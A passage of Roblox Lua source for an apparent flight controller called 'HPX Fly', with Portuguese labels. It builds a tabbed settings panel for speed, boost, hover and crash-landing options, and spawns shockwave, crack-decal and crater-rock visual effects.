					flightState.takeoffsEnabled = C
					FlyController.persistSettings()
					if rg.takeoffTabSwitch then
						rg.takeoffTabSwitch(C)
					end
				end)
				Jg.frame.Parent = E
				local Eg = Jg.toggle
				rg.takeoffToggleHandle = Eg
				u = u + 1
				local Ng = o(u, "Pousos suaves", flightState.smoothLandingsEnabled, function(C)
					flightState.smoothLandingsEnabled = C
					FlyController.persistSettings()
				end)
				Ng.frame.Parent = E
				local Ag = Ng.toggle
				u = u + 1
				local og = Q(E, u, "Tremor da tela no impulso", function()
					return flightState.boostShakeIntensity
				end, function(C)
					flightState.boostShakeIntensity = C
					FlyController.persistSettings()
				end, false, 0, 3)
				u = u + 1
				local tg = X(u, "Restaurar tremor da tela", function()
					flightState.boostShakeIntensity = 1
					og.apply(1)
					FlyController.persistSettings()
				end)
				u = u + 1
				local Lg = o(u, "Primeira pessoa", flightState.fpWanted, function(C)
					flightState.fpWanted = C
					if C then
						if flightState.flying then
							FlyController.enterFirstPerson()
						else
							FlyController.notify(
								"Primeira pessoa",
								"Funciona apenas durante o voo e sera ativada assim que voce decolar.",
								Yg,
								"info",
								3
							)
						end
					else
						FlyController.exitFirstPerson()
					end
				end)
				Lg.frame.Parent = E
				rg.firstPersonToggle = Lg.toggle
				u = u + 1
				local Hg = L(u, "Deslizamento", function()
					return flightState.driftAmount
				end, function(C)
					flightState.driftAmount = math.clamp(C, 0, 1)
					FlyController.persistSettings()
				end, 0, 1)
				Hg.frame.Parent = E
				local eg = Hg.slider
				u = u + 1
				local Og = X(u, "Restaurar deslizamento", function()
					flightState.driftAmount = 0
					eg.setVal(0)
					FlyController.persistSettings()
				end)
				u = u + 1
				do
					local C = Instance.new("TextButton")
					C.Size = UDim2.new(1, 0, 0, 34)
					C.BackgroundColor3 = Fg
					C.BackgroundTransparency = 0.88
					C.AutoButtonColor = false
					C.Text = ""
					C.LayoutOrder = u
					u = u + 1
					C.Parent = E;
					(Instance.new("UICorner", C)).CornerRadius = UDim.new(0, 12)
					local J = Instance.new("UIStroke", C)
					J.Color = hg
					J.Transparency = 0.7
					J.Thickness = 1
					local N = Instance.new("TextLabel", C)
					N.Size = UDim2.new(1, -28, 1, 0)
					N.Position = UDim2.new(0, 14, 0, 0)
					N.BackgroundTransparency = 1
					N.TextColor3 = Color3.fromRGB(255, 255, 255)
					N.TextSize = 11
					N.TextWrapped = true
					N.TextScaled = true
					Instance.new("UITextSizeConstraint", N).MaxTextSize = N.TextSize
					N.Font = Enum.Font.GothamBold
					N.TextXAlignment = Enum.TextXAlignment.Left
					N.Text = "AVANÇADO  \226\150\182"
					local t = Instance.new("Frame")
					t.Size = UDim2.new(1, 0, 0, 0)
					t.AutomaticSize = Enum.AutomaticSize.Y
					t.BackgroundTransparency = 1
					t.Visible = false
					t.LayoutOrder = u
					u = u + 1
					t.Parent = E
					local L = Instance.new("UIListLayout")
					L.Padding = UDim.new(0, 8)
					L.SortOrder = Enum.SortOrder.LayoutOrder
					L.Parent = t
					C.MouseButton1Click:Connect(function()
						t.Visible = not t.Visible
						N.Text = "AVANÇADO  " .. (t.Visible and "\226\150\188" or "\226\150\182")
					end)
					local l = 0
					local function H(U)
						l = l + 1
						U.LayoutOrder = l
						U.Parent = t
						return U
					end
					local function e(C, J, E)
						local N = o(0, C, flightState[J], function(C)
							flightState[J] = C
							FlyController.persistSettings()
							if E then
								E(C)
							end
						end)
						H(N.frame)
						return N.toggle
					end
					H(A("ATERRISSAGENS DE IMPACTO", 0))
					local O = Q(t, 0, "Angulo maximo de mergulho (graus)", function()
						return flightState.crashDiveAngle
					end, function(U)
						flightState.crashDiveAngle = math.floor(math.clamp(U, 10, 80) + 0.5)
					end, true, 10, 80)
					H(O.container)
					local P = Instance.new("TextLabel")
					P.Size = UDim2.new(1, 0, 0, 0)
					P.AutomaticSize = Enum.AutomaticSize.Y
					P.BackgroundTransparency = 1
					P.Text =
						"Define o quanto voce pode se afastar da queda vertical e ainda causar uma aterrissagem de impacto. Em angulos menores, voce desliza pelo chao."
					P.TextColor3 = dg
					P.TextSize = 10
					P.Font = Enum.Font.Gotham
					P.TextWrapped = true
					P.TextXAlignment = Enum.TextXAlignment.Left
					H(P)
					H(X(0, "Restaurar angulo de impacto", function()
						flightState.crashDiveAngle = flightConfig.CRASH_DIVE_ANGLE_DEFAULT
						O.apply(flightConfig.CRASH_DIVE_ANGLE_DEFAULT)
					end))
					H(A("SENSACAO DE VOO", 0))
					local D = e("Variacao de velocidade", "speedFluctuation")
					local B = e("Atraso para carregar impulso", "boostChargeDelayEnabled")
					local Z = e("Inclinar a camera nas curvas", "camBankEnabled")
					H(A("GIROS", 0))
					local F = e("Girar em inclinacoes fortes", "leanRollsEnabled")
					local v = e("Espirais aleatorias no impulso", "spiralsEnabled")
					H(X(0, "Restaurar ajustes avancados", function()
						flightState.crashDiveAngle = flightConfig.CRASH_DIVE_ANGLE_DEFAULT
						O.apply(flightConfig.CRASH_DIVE_ANGLE_DEFAULT)
						flightState.speedFluctuation = true
						D.set(true)
						flightState.boostChargeDelayEnabled = true
						B.set(true)
						flightState.camBankEnabled = true
						Z.set(true)
						flightState.leanRollsEnabled = false
						F.set(false)
						flightState.spiralsEnabled = false
						v.set(false)
						FlyController.persistSettings()
					end))
				end
				A("MULTIPLICADORES DE VELOCIDADE", u)
				u = u + 1
				local Pg = Q(E, u, "Velocidade base", function()
					return r
				end, function(U)
					r = U
				end, false, 0.1, 10)
				u = u + 1
				local ug = Q(E, u, "Boost 1", function()
					return k
				end, function(U)
					k = U
				end, false, 0.1, 10)
				u = u + 1
				local Dg = Q(E, u, "Boost 2", function()
					return m
				end, function(U)
					m = U
				end, false, 0.1, 10)
				u = u + 1
				local Bg = Q(E, u, "Boost 3", function()
					return M
				end, function(U)
					M = U
				end, false, 0.1, 10)
				u = u + 1
				local Zg = Q(E, u, "Boost 4", function()
					return T
				end, function(U)
					T = U
				end, false, 0.1, 10)
				u = u + 1
				local vg = X(u, "Restaurar velocidades", function()
					r, k, m = 1, 1, 1
					M, T = 1, 1
					Pg.apply(1)
					ug.apply(1)
					Dg.apply(1)
					Bg.apply(1)
					Zg.apply(1)
					FlyController.persistSettings()
				end)
				u = u + 1
				A("FLUTUACAO", u)
				u = u + 1
				local qg = o(u, "Flutuar", flightState.hoverEnabled, function(C)
					flightState.hoverEnabled = C
					FlyController.persistSettings()
				end)
				qg.frame.Parent = E
				local Wg = qg.toggle
				u = u + 1
				local wg = Q(E, u, "Altura da flutuacao", function()
					return S
				end, function(U)
					S = U
				end, true, 0.5, 2)
				u = u + 1
				local Vg = Q(E, u, "Velocidade da flutuacao", function()
					return K
				end, function(U)
					K = U
				end, true, 1, 5)
				u = u + 1
				local Qg = X(u, "Restaurar flutuacao", function()
					flightState.hoverEnabled = true
					Wg.set(true)
					S = a
					K = z
					wg.apply(a)
					Vg.apply(z)
					FlyController.persistSettings()
				end)
				u = u + 1
				A("CREDITOS", u)
				u = u + 1
				local mg = Instance.new("Frame")
				mg.Size = UDim2.new(1, 0, 0, 52)
				mg.BackgroundColor3 = Color3.fromRGB(18, 18, 18)
				mg.BackgroundTransparency = 0.04
				mg.LayoutOrder = u
				mg.Parent = E;
				(Instance.new("UICorner", mg)).CornerRadius = UDim.new(0, 13)
				local Mg = Instance.new("UIStroke", mg)
				Mg.Color = hg
				Mg.Transparency = 0.5
				Mg.Thickness = 1
				local Tg = Instance.new("TextLabel", mg)
				Tg.Size = UDim2.new(1, -28, 1, -12)
				Tg.Position = UDim2.new(0, 14, 0, 6)
				Tg.BackgroundTransparency = 1
				Tg.Text = "Criado Druts.dev"
				Tg.TextColor3 = fg
				Tg.TextSize = 14
				Tg.Font = Enum.Font.GothamBold
				Tg.TextWrapped = false
				Tg.TextXAlignment = Enum.TextXAlignment.Left
				Tg.TextYAlignment = Enum.TextYAlignment.Center
				return E
			end
			local function G()
				if rg.container and rg.container.Parent then return end
				local screen = H()
				local panel = Instance.new("CanvasGroup")
				panel.Name = "Panel"
				panel.AnchorPoint = Vector2.new(0.5, 0.5)
				panel.Position = UDim2.fromScale(0.5, 0.5)
				panel.BackgroundTransparency = 1
				panel.GroupTransparency = 1
				panel.Visible = false
				panel.Parent = screen
				rg.container = panel

				local card = Instance.new("Frame")
				card.Name = "Card"
				card.BackgroundColor3 = vg
				card.BorderSizePixel = 0
				card.ClipsDescendants = true
				card.Parent = panel
				rg.card = card
				Instance.new("UICorner", card).CornerRadius = UDim.new(0, 16)
				local border = Instance.new("UIStroke", card)
				border.Color = Color3.fromRGB(166, 166, 166)
				border.Transparency = 0.32
				border.Thickness = 1.5

				local header = Instance.new("TextLabel")
				header.Name = "Title"
				header.Size = UDim2.new(1, -54, 0, 36)
				header.Position = UDim2.fromOffset(13, 0)
				header.BackgroundTransparency = 1
				header.TextColor3 = cg
				header.Font = Enum.Font.GothamBold
				header.TextSize = 15
				header.TextXAlignment = Enum.TextXAlignment.Left
				header.Active = true
				header.Parent = card
				local close = Instance.new("TextButton")
				close.Name = "Fechar"
				close.Size = UDim2.fromOffset(38, 36)
				close.Position = UDim2.new(1, -40, 0, 0)
				close.BackgroundTransparency = 1
				close.TextColor3 = Color3.fromRGB(220, 220, 220)
				close.Text = "×"
				close.Font = Enum.Font.GothamMedium
				close.TextSize = 24
				close.Parent = card
				close.Activated:Connect(function()
					if rg.open then Vg() end
				end)

				local content = Instance.new("Frame")
				content.Name = "Content"
				content.Size = UDim2.new(1, -22, 1, -46)
				content.Position = UDim2.fromOffset(11, 36)
				content.BackgroundTransparency = 1
				content.Parent = card
				local tabs = {
					{key="idles", label="Poses", icon="rbxassetid://137427268515018"},
					{key="takeoffs", label="Decolar", icon="rbxassetid://122852532412664"},
					{key="boosts", label="Impulsos", icon="rbxassetid://103294046656464"},
					{key="settings", label="Ajustes", icon="rbxassetid://96884028487850"},
				}
				local function moveTo(x, y)
					local room = (screen.AbsoluteSize - panel.AbsoluteSize) * 0.5
					local dx, dy = math.max(0, room.X - 4), math.max(0, room.Y - 4)
					panel.Position = UDim2.new(0.5, math.clamp(x, -dx, dx), 0.5, math.clamp(y, -dy, dy))
				end
				local function layout()
					if rg.closeBoostDropdown then rg.closeBoostDropdown() end
					local size = screen.AbsoluteSize
					if size.X < 1 or size.Y < 1 then return end
					local height = math.floor(math.min(384, size.Y * 0.75, 126 + size.Y * 0.41))
					local diameter = math.clamp(math.floor(math.min(height * 0.19, size.X * 0.145)), 36, 60)
					local width = math.min(math.floor(size.X * 0.93), diameter + 16 + math.clamp(math.floor(height * 0.79), 250, 304))
					local inset = diameter + 13
					panel.Size = UDim2.fromOffset(width, height)
					card.Position = UDim2.fromOffset(inset, 3)
					card.Size = UDim2.new(1, -inset - 3, 1, -6)
					for index, tab in ipairs(tabs) do
						local top = 5 + math.round((height - diameter - 10) * (index - 1) / (#tabs - 1))
						tab.button.Size = UDim2.fromOffset(diameter, diameter)
						tab.button.Position = UDim2.fromOffset(3, top)
					end
					if not rg.slideTween then moveTo(panel.Position.X.Offset, panel.Position.Y.Offset) end
				end
				local selected
				local function selectTab(key)
					if key == selected then return end
					if rg.closeBoostDropdown then rg.closeBoostDropdown() end
					selected = key
					for _, tab in ipairs(tabs) do
						local active = tab.key == key
						tab.page.Visible = active
						tab.button:SetAttribute("Selecionada", active)
						tab.button.BackgroundColor3 = active and Fg or Color3.fromRGB(172, 172, 172)
						tab.stroke.Color = active and vg or Color3.fromRGB(45, 45, 45)
						tab.stroke.Thickness = active and 2.5 or 1
						tab.iconView.ImageTransparency = active and 0 or 0.12
						if active then header.Text = tab.label end
					end
				end
				for _, tab in ipairs(tabs) do
					local button = Instance.new("ImageButton")
					button.Name = tab.label
					button.AutoButtonColor = true
					button.Image = ""
					button.BorderSizePixel = 0
					button.Parent = panel
					Instance.new("UICorner", button).CornerRadius = UDim.new(0.5, 0)
					tab.button = button
					tab.stroke = Instance.new("UIStroke", button)
					local icon = Instance.new("ImageLabel")
					icon.Name = "Icon"
					icon.BackgroundTransparency = 1
					icon.AnchorPoint = Vector2.new(0.5, 0.5)
					icon.Position = UDim2.fromScale(0.5, 0.5)
					icon.Size = UDim2.fromScale(0.88, 0.88)
					icon.Image = tab.icon
					icon.ScaleType = Enum.ScaleType.Fit
					icon.Parent = button
					tab.iconView = icon
					button.Activated:Connect(function() selectTab(tab.key) end)
				end
				layout()
				tabs[1].page = I(content)
				tabs[2].page = x(content)
				tabs[3].page = g(content, card)
				tabs[4].page = p(content)
				for _, tab in ipairs(tabs) do tab.page.Name = tab.key end
				rg.switchTab = selectTab
				selectTab("idles")

				-- Só o cabeçalho arrasta o painel. A lista fica livre para rolar no toque.
				local dragging, start, origin
				header.InputBegan:Connect(function(input)
					if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
					if rg.slideTween then return end
					if rg.closeBoostDropdown then rg.closeBoostDropdown() end
					dragging, start, origin = input, input.Position, panel.Position
				end)
				local drag = UserInputService.InputChanged:Connect(function(input)
					if not dragging or not rg.open then return end
					if input ~= dragging and not (dragging.UserInputType == Enum.UserInputType.MouseButton1 and input.UserInputType == Enum.UserInputType.MouseMovement) then return end
					local delta = input.Position - start
					moveTo(origin.X.Offset + delta.X, origin.Y.Offset + delta.Y)
				end)
				local release = UserInputService.InputEnded:Connect(function(input)
					if input == dragging then dragging = nil end
				end)
				local resize = screen:GetPropertyChangedSignal("AbsoluteSize"):Connect(layout)
				panel.Destroying:Once(function()
					drag:Disconnect()
					release:Disconnect()
					resize:Disconnect()
				end)
			end
			Qg = function()
				G()
				local C = rg.container
				local N = rg.slidePosition or C.Position
				rg.slidePosition = N
				rg.slideTween = nil
				rg.open = true
				runtime.guiOpen = true
				runtime.guiOpenedOnce = true
				C.Visible = true
				C.Position = N + UDim2.new(0, 0, 0, 26)
				C.GroupTransparency = 1
				local openTween = FlyController.uiTween(C, { Position = N }, 0.45, Enum.EasingStyle.Back)
				rg.slideTween = openTween
				openTween.Completed:Once(function()
					if rg.slideTween == openTween then
						rg.slidePosition = nil
						rg.slideTween = nil
					end
				end)
				FlyController.uiTween(C, { GroupTransparency = 0 }, 0.3, Enum.EasingStyle.Sine)
			end
			local function Jg()
				local C = rg.container
				if not C then
					return
				end
				if rg.closeBoostDropdown then rg.closeBoostDropdown() end
				rg.open = false
				runtime.guiOpen = false
				local J = rg.slidePosition or C.Position
				rg.slidePosition = J
				rg.slideTween = nil
				local closeTween = FlyController.uiTween(
					C,
					{ Position = J + UDim2.new(0, 0, 0, 26) },
					0.3,
					Enum.EasingStyle.Quint,
					Enum.EasingDirection.In
				)
				rg.slideTween = closeTween
				FlyController.uiTween(C, { GroupTransparency = 1 }, 0.25, Enum.EasingStyle.Sine)
				task.delay(0.32, function()
					if rg.slideTween == closeTween and C.Parent then
						C.Visible = false
						C.Position = J
						rg.slidePosition = nil
						rg.slideTween = nil
					end
				end)
			end
			Vg = function()
				if runtime.killed then
					return false
				end
				local wasOpen = rg.open
				local ok, message = xpcall(function()
					if rg.open then
						Jg()
					else
						Qg()
					end
				end, debug.traceback)
				if not ok then
					if not wasOpen then
						pcall(function()
							if rg.container then
								rg.container:Destroy()
							end
						end)
						rg.container = nil
						rg.card = nil
						rg.slidePosition = nil
						rg.slideTween = nil
						rg.open = false
						runtime.guiOpen = false
					end
					warn("[Hpxfly] Nao foi possivel abrir/fechar o painel:\n" .. tostring(message))
				end
				return ok
			end
			function runtime.openPanel()
				if runtime.killed then
					return false
				end
				if rg.open then
					return true
				end
				return Vg()
			end
			function runtime.toggleFlyMenu()
				if not isMainFlyButtonEnabled() or startup.capturing then
					return
				end
				Vg()
			end
			function runtime.handleMenuInput(input)
				if input.KeyCode == flightConfig.KEY_MENU
					and not rg.capturing and os.clock() >= rg.inputLockUntil
					and not UserInputService:GetFocusedTextBox() then
					runtime.toggleFlyMenu()
					return true
				end
				return false
			end
		end
		FlyController._buildSettingsUI()
		function runtime.maybeShowCrashHint()
			if runtime.crashHintShown then
				return
			end
			if runtime.hasSeenCrashHint() then
				return
			end
			runtime.crashHintShown = true
			runtime.markCrashHintSeen()
			task.delay(1.8, function()
				if runtime.killed then
					return
				end
				pcall(function()
					FlyController.notify(
						"HPX Fly",
						"As aterrissagens de impacto e colisoes com paredes podem ser desativadas em Ajustes.",
						Yg,
						"info",
						8,
						"flying",
						function()
							if runtime.killed then
								return
							end
							if not rg.open then
								Vg()
							end
							if rg.switchTab then
								rg.switchTab("settings")
							end
							task.wait()
							if rg.scrollToCrashSettings then
								rg.scrollToCrashSettings()
							end
						end
					)
				end)
			end)
		end
		function FlyController.clearTilt()
			g.lastTiltDir = 0
			if flightState.flying and (not g.active or not g.active.IsPlaying) then
				FlyController.playCurrentIdle()
			end
		end
		function FlyController.updateTilt(C)
			if C == g.lastTiltDir then
				return
			end
			g.lastTiltDir = C
			if C == 0 then
				if flightState.flying and (not g.active or not g.active.IsPlaying) then
					FlyController.playCurrentIdle()
				end
			end
		end
		function FlyController.boostMultiplierFor(U)
			if U == 1 then
				return k
			elseif U == 2 then
				return m
			elseif U == 3 then
				return M
			elseif U == 4 then
				return T
			end
			return 1
		end
		function FlyController.currentSpeed()
			if flightState.boostLevel == 0 then
				return (flightConfig.BASE_SPEED * r) * flightState.speedScale
			end
			local C = flightConfig.BOOST_SPEEDS[flightState.boostLevel] or flightConfig.BASE_SPEED
			return (C * FlyController.boostMultiplierFor(flightState.boostLevel)) * flightState.speedScale
		end
		local kg = 10
		local mg = -1
		local Mg = {
			ring = {
				meshId = "rbxassetid://643098245",
				textureId = "rbxassetid://1370489482",
				offset = Vector3.new(0, 0, 0),
				originalSize = Vector3.new(25, 8, 25),
				color = Color3.fromRGB(220, 38, 52),
				scale = 0.2,
				expandSize = 2.5,
				expandDuration = 2,
				fadeDelay = 0.3,
				fadeDuration = 0.7,
			},
			glow = {
				meshId = "rbxassetid://4316118084",
				textureId = "rbxassetid://1370489482",
				offset = Vector3.new(0, 8, 0),
				originalSize = Vector3.new(24, 26, 24),
				color = Color3.fromRGB(132, 14, 28),
				scale = 0.3,
				expandSize = 2,
				expandDuration = 1,
				fadeDelay = 0.5,
				fadeDuration = 0.8,
			},
			electricity = {
				meshId = "rbxassetid://903888897",
				textureId = "rbxassetid://1370489482",
				offset = Vector3.new(0, 28, 0),
				originalSize = Vector3.new(48, 32, 58),
				color = Color3.fromRGB(255, 255, 255),
				scale = 0.2,
				expandSize = 2,
				expandDuration = 2,
				fadeDelay = 0.4,
				fadeDuration = 0.9,
			},
		}
		function FlyController.spawnShockwaveMesh(U, C, J)
			local E = (C - (J.LookVector * kg)) + Vector3.new(0, mg, 0)
			local A = ((C - E)).Unit
			local o = CFrame.lookAt(E, E + A)
			local t = o + (U.offset * U.scale)
			local L = t * CFrame.Angles(math.rad(90), 0, 0)
			local X = Instance.new("Part")
			X.Size = U.originalSize * U.scale
			X.CFrame = L
			X.Anchored = true
			X.CanCollide = false
			X.CanQuery = false
			X.Material = Enum.Material.ForceField
			X.Color = U.color
			X.Transparency = 0.45
			X.Parent = workspace
			local l = Instance.new("SpecialMesh", X)
			l.MeshType = Enum.MeshType.FileMesh
			l.MeshId = U.meshId
			l.TextureId = U.textureId
			l.Scale = Vector3.new(U.scale, U.scale, U.scale)
			local H = U.scale * U.expandSize;
			(TweenService:Create(
				l,
				TweenInfo.new(U.expandDuration, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
				{ Scale = Vector3.new(H, H, H) }
				)):Play()
			task.delay(U.fadeDelay, function()
				(TweenService:Create(
					X,
					TweenInfo.new(U.fadeDuration, Enum.EasingStyle.Quad, Enum.EasingDirection.In),
					{ Transparency = 1 }
					)):Play()
			end)
			local e = X.CFrame
			local O = true
			task.spawn(function()
				while O do
					X.CFrame = e * CFrame.Angles(0, math.rad(math.random(0, 360)), 0)
					task.wait(math.random(4, 12) / 100)
				end
			end)
			task.delay(1.5, function()
				O = false
				pcall(function()
					X:Destroy()
				end)
			end)
		end
		function FlyController.spawnShockwave()
			if not flightState.vfxEnabled then
				return
			end
			if not rootPart or not rootPart.Parent then
				return
			end
			local C = rootPart.Position
			local J = rootPart.CFrame
			for E, N in pairs(Mg) do
				task.spawn(function()
					FlyController.spawnShockwaveMesh(N, C, J)
				end)
			end
		end
		function FlyController.setBoost(C)
			C = math.clamp(C, 0, #flightConfig.BOOST_SPEEDS)
			if flightState.isCharging then
				return
			end
			if C == 0 then
				FlyController.updateBoostLevel(0)
				flightState.speedScale = 1
				FlyController.clearTilt()
				FlyController.playCurrentIdle()
				return
			end
			local E = flightState.boostChargeDelayEnabled and (flightConfig.BOOST_CHARGE_TIMES[C] or 0) or 0
			FlyController.updateBoostLevel(C)
			flightState.lastBoostedTime = os.clock()
			FlyController.clearTilt()
			FlyController.playBoostLevelAnim(C)
			FlyController.triggerBoostShake(C)
			if E <= 0 then
				flightState.speedScale = 1
				flightState.isCharging = false
				FlyController.playBoostSound(C)
				FlyController.triggerPostDecelShake(C)
				FlyController.spawnShockwave()
				return
			end
			flightState.isCharging = true
			local N = flightState.speedScale
			local A = 0
			local o = C
			local t
			t = RunService.Heartbeat:Connect(function(J)
				A = A + J
				if A < E then
					local U = 1 - (1 - A / E) ^ 3
					local J = flightConfig.BOOST_CHARGE_FACTORS[C] or 0.12
					flightState.speedScale = N + (J - N) * U
				else
					t:Disconnect()
					flightState.speedScale = 1
					flightState.isCharging = false
					if flightState.boostLevel == o and flightState.flying then
						FlyController.triggerPostDecelShake(C)
						FlyController.playBoostSound(C)
						FlyController.spawnShockwave()
					end
				end
			end)
			x[#x + 1] = t
		end
		function FlyController.cycleBoost(maxLevel)
			if not flightState.flying then
				return
			end
			if flightState.transitioning then
				return
			end
			if flightState.isCharging then
				return
			end
			if CW and CW.locked then
				return
			end
			if WI and WI.locked then
				return
			end
			if flightState.boostLevel == 0 then
				local camera = workspace.CurrentCamera
				local movement = FlyController.getMovementInput(camera and camera.CFrame)
				if movement.Magnitude <= 0.01 then return end
			end
			local limit = maxLevel or #flightConfig.BOOST_SPEEDS
			local nextLevel = flightState.boostLevel < limit and flightState.boostLevel + 1 or 1
			FlyController.setBoost(nextLevel)
		end
		local Tg = { "rbxassetid://71884395081016", "rbxassetid://138938963755476" }
		local ag = 40
		local zg = { conn = nil, locked = false }
		local Sg = { locked = false, conn = nil }
		local Kg
		function FlyController.spawnCrackDecal(U, C, E, N)
			if not flightState.vfxEnabled then
				return
			end
			N = math.clamp(N or 1, 0.65, 2.4)
			do
				local J = RaycastParams.new()
				J.FilterDescendantsInstances = { character }
				J.FilterType = Enum.RaycastFilterType.Exclude
				J.RespectCanCollide = true
				local N = E.Unit
				local A = math.abs(N:Dot(Vector3.new(0, 1, 0))) < 0.95 and Vector3.new(0, 1, 0)
					or Vector3.new(1, 0, 0)
				local o = (N:Cross(A)).Unit
				local t = (o:Cross(N)).Unit
				local L = { Vector3.new(0, 0, 0), o * 0.7, -o * 0.7, t * 0.7, -t * 0.7 }
				local X = nil
				for U, E in ipairs(L) do
					local A = (C + N * 5) + E
					X = workspace:Raycast(A, -N * 10, J)
					if X then
						break
					end
				end
				if X then
					C = X.Position
					E = X.Normal
					U = X.Instance
				end
			end
			local A = E.Unit
			local o = math.abs(A:Dot(Vector3.new(0, 1, 0))) < 0.95 and Vector3.new(0, 1, 0)
				or Vector3.new(1, 0, 0)
			local t = (A:Cross(o)).Unit
			local L = (t:Cross(A)).Unit
			local X = CFrame.fromMatrix(C + A * 0.05, t, L, -A)
			local function l(U, C, J)
				local E, N = pcall(function()
					return U.CFrame:PointToObjectSpace(C)
				end)
				local A, o = pcall(function()
					return U.CFrame:VectorToObjectSpace(J)
				end)
				if not (E and A) then
					return math.huge
				end
				local t = U.Size * 0.5
				local L = math.huge
				for U, C in ipairs({ "X", "Y", "Z" }) do
					local J, E, A = N[C], o[C], t[C]
					if math.abs(E) > 1e-05 then
						local U = math.max((-A - J) / E, (A - J) / E)
						if U >= 0 then
							L = math.min(L, U)
						end
					end
				end
				return L
			end
			local e = RaycastParams.new()
			e.FilterDescendantsInstances = { character }
			e.FilterType = Enum.RaycastFilterType.Exclude
			e.RespectCanCollide = true
			local function O(J, E)
				if U and U:IsA("BasePart") then
					return math.min(l(U, C, J), E)
				end
				local N = 0
				local o = 6
				for U = 1, o, 1 do
					local t = E * (U / o)
					local L = C + J * t
					local X = workspace:Raycast(L + A * 1, -A * 2.5, e)
					local l = X ~= nil
					if l and X.Instance ~= workspace.Terrain then
						if not X.Instance:IsA("BasePart") then
							l = false
						elseif X.Instance.Transparency >= 0.95 then
							l = false
						end
					end
					if l then
						N = t
					else
						break
					end
				end
				return N
			end
			local P = 50
			for U, C in ipairs(Tg) do
				local E = (U == 1) and 0 or 45
				local A = math.rad(E)
				local o = (10 + U * 2) * N
				local l = (o * (math.abs(math.cos(A)) + math.abs(math.sin(A)))) * 0.5
				local H = O(t, l)
				local e = O(-t, l)
				local u = O(L, l)
				local D = O(-L, l)
				local B = math.max(H + e, 0.2)
				local Z = math.max(u + D, 0.2)
				local F = (H - e) * 0.5
				local v = (u - D) * 0.5
				local q = Instance.new("Part")
				q.Name = "IFlyCrack"
				q.Anchored = true
				q.CanCollide = false
				q.CanQuery = false
				q.CanTouch = false
				q.CastShadow = false
				q.Size = Vector3.new(o, o, 0.05)
				q.CFrame = X
				q.Transparency = 1
				q.Parent = workspace
				local h = Instance.new("SurfaceGui")
				h.Face = Enum.NormalId.Front
				h.SizingMode = Enum.SurfaceGuiSizingMode.PixelsPerStud
				h.PixelsPerStud = P
				h.LightInfluence = 0
				h.Parent = q
				local W = Instance.new("Frame")
				W.AnchorPoint = Vector2.new(0.5, 0.5)
				W.Size = UDim2.new(0, B * P, 0, Z * P)
				W.Position = UDim2.new(0.5, F * P, 0.5, -v * P)
				W.BackgroundTransparency = 1
				W.ClipsDescendants = true
				W.Parent = h
				local c = Instance.new("ImageLabel")
				c.BackgroundTransparency = 1
				c.Image = C
				c.AnchorPoint = Vector2.new(0.5, 0.5)
				c.Size = UDim2.new(0, o * P, 0, o * P)
				c.Position = UDim2.new(0.5, -F * P, 0.5, v * P)
				c.Rotation = E
				c.ImageTransparency = 0
				c.Parent = W
				task.spawn(function()
					local C, E = 0, (U == 1) and 45 or 35
					while C < E do
						local U = RunService.Heartbeat:Wait()
						C = C + U
						local N = math.clamp(C / E, 0, 1)
						pcall(function()
							c.ImageTransparency = N * N
						end)
					end
					pcall(function()
						q:Destroy()
					end)
				end)
			end
		end
		function runtime.tryGetTerrainColor(U)
			local C, J = pcall(function()
				return workspace.Terrain:GetMaterialColor(U)
			end)
			if C then
				return true, J
			end
			return false, nil
		end
		function FlyController.spawnCrashEffect(J, E, A, o)
			if not flightState.vfxEnabled then
				return
			end
			o = math.clamp(o or 1, 0.65, 2.4)
			local t = o
			local L = RaycastParams.new()
			L.FilterDescendantsInstances = { character }
			L.FilterType = Enum.RaycastFilterType.Exclude
			L.RespectCanCollide = true
			local X = Enum.Material.Concrete
			local e = Color3.fromRGB(130, 130, 130)
			local O = true
			local P = workspace:Raycast(E + Vector3.new(0, 2, 0), Vector3.new(0, -5, 0), L)
			if P then
				if P.Instance == workspace.Terrain then
					X = P.Material
					local U, C = runtime.tryGetTerrainColor(P.Material)
					if U then
						e = C
					else
						O = false
					end
				elseif P.Instance and P.Instance:IsA("BasePart") then
					X = P.Instance.Material
					e = P.Instance.Color
				end
			end
			local u = A.Unit
			FlyController.spawnCrackDecal(J, E, A, o)
			local D = RaycastParams.new()
			local B = { character }
			for U, C in ipairs(Players:GetPlayers()) do
				if C.Character then
					table.insert(B, C.Character)
				end
			end
			D.FilterDescendantsInstances = B
			D.FilterType = Enum.RaycastFilterType.Exclude
			D.RespectCanCollide = true
			local function Z(U, C, J, A, o, t, L)
				local H = (math.random() * math.pi) * 2
				for O = 1, C, 1 do
					local P = (H + ((O / C) * math.pi) * 2) + ((math.random() - 0.5) * ((math.pi * 2) / C)) * 0.5
					local u = U * (0.9 + math.random() * 0.25)
					local B = math.cos(P) * u
					local Z = math.sin(P) * u
					local F = Vector3.new(E.X + B, E.Y + 6, E.Z + Z)
					local v = workspace:Raycast(F, Vector3.new(0, -14, 0), D)
					if v then
						local U, H = X, e
						local P = true
						if v.Instance == workspace.Terrain then
							U = v.Material
							local C, J = runtime.tryGetTerrainColor(v.Material)
							if C then
								H = J
							else
								P = false
							end
						elseif v.Instance:IsA("BasePart") then
							U = v.Instance.Material
							H = v.Instance.Color
						end
						if P then
							local X = J + math.random() * (A - J)
							local l = X * (1.1 + math.random() * 0.6)
							local e = X * (0.55 + math.random() * 0.35)
							local P = Instance.new("Part")
							P.Name = "IFlyCraterRock"
							P.Anchored = true
							P.CanCollide = false
							P.CanQuery = false
							P.CanTouch = false
							P.CastShadow = true
							P.Material = U
							P.Color = H
							P.Size = Vector3.new(X, l, e)
							local u = v.Position
							local D = CFrame.lookAt(u, Vector3.new(E.X, u.Y, E.Z))
							local B = math.rad(o + math.random() * (t - o))
							local Z =
								CFrame.Angles(0, math.rad(math.random(-12, 12)), math.rad(math.random(-8, 8)))
							local F = (D * CFrame.Angles(B, 0, 0)) * Z
							P.CFrame = F * CFrame.new(0, -(l + L), 0)
							P.Parent = workspace
							local q = (O / C) * 0.08 + math.random() * 0.05
							task.delay(q, function()
								if not P.Parent then
									return
								end
								(TweenService:Create(
									P,
									TweenInfo.new(0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out),
									{ CFrame = F * CFrame.new(0, -l * 0.45, 0) }
									)):Play()
							end)
							task.delay(ag + math.random() * 4, function()
								if not P.Parent then
									return
								end
								P.CanCollide = false
								(TweenService:Create(
									P,
									TweenInfo.new(1.1, Enum.EasingStyle.Back, Enum.EasingDirection.In),
